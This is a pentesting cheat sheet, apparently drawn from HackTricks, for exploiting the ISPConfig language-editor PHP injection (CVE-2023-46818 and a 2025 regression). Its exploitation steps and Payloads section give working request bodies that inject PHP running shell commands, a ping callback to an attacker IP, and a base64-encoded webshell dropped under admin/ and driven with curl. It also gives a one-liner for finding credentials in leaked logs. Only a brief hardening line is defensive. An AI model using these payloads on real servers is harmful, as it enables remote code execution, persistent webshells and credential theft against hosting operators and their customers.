# ISPConfig Language Editor PHP Code Injection (CVE-2023-46818 + 2025 regression)

`network-services-pentesting/pentesting-web/ispconfig.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/ispconfig.md)

> ISPConfig's superadmin language-file editor writes attacker-supplied PHP from a malformed translation record into a language file that the app executes, yielding RCE in the web context (root if PHP runs as root).

## Fire when you see (fingerprints)
- ISPConfig hosting control panel; web root often /var/www/ispconfig
- Admin UI vhost, sometimes bound to localhost (e.g. 127.0.0.1:8080)
- Vulnerable versions: <= 3.2.11 (fixed 3.2.11p1); regression in 3.3.0/3.3.0p1 (fixed 3.3.0p2)
- Endpoint /admin/language_edit.php; cookie ispconfig_auth=
- Config admin_allow_langedit=yes in /usr/local/ispconfig/security/security_settings.ini


## Detection
- Confirm you can log in as built-in superadmin account 'admin' (other roles not affected)
- Confirm language editor enabled (admin_allow_langedit=yes)
- OOB test: inject records[] with ping -c 1 <your-ip> and watch for ICMP
- Check world-readable rotated logs on 3.3.0/3.3.0p1 for leaked creds


## Exploitation
- Step 1: POST /admin/language_edit.php to initialize the form and parse CSRF fields (csrf_id, csrf_key) from the HTML response
- Step 2: POST again with the CSRF fields plus a malicious translation record records[]=<?php ... ?> which gets written to a language file and executed
- Step 3: use file_put_contents to drop a webshell under a web-reachable path (admin/), base64-decoding the payload to avoid bad chars


## Escalation
- If PHP runs as root (e.g. php -S started by root) -> immediate root RCE; otherwise code execution as web server user
- Metasploit module can attempt to enable admin_allow_langedit when disabled (needs admin creds with system-config access)
- World-readable rotated logs (3.3.0/3.3.0p1) under /usr/local/ispconfig/interface/log/ may leak credentials if debug logging was on


## Payloads
```
lang=en&module=admin&file=messages&csrf_id=<id>&csrf_key=<key>&records[]=<?php echo shell_exec('id'); ?>
records[]=<?php echo shell_exec('ping -c 1 10.10.14.6'); ?>
records[]=<?php file_put_contents('admin/pwn.txt','owned'); ?>
records[]=<?php file_put_contents('admin/shell.php', base64_decode('PD9waHAgc3lzdGVtKCRfUkVRVUVTVFsiY21kIl0pIDsgPz4K')); ?>
curl 'http://127.0.0.1:9001/admin/shell.php?cmd=id'
```


## Tools
- bipbopbup/CVE-2023-46818-python-exploit
- Metasploit exploit/linux/http/ispconfig_lang_edit_php_code_injection (released Jul 2025)
- ssh -L port forward for localhost-bound panels
- curl (webshell use)


## Notes
- Base64-encode the webshell body to avoid bad characters in the POST
- Hardening: upgrade to 3.2.11p1 / 3.3.0p2, set admin_allow_langedit=no, don't run panel as root, enforce strong auth on built-in admin
- Log-leak hunt: find /usr/local/ispconfig/interface/log -type f -perm -004 -name '*.gz' -exec zcat {} + | head

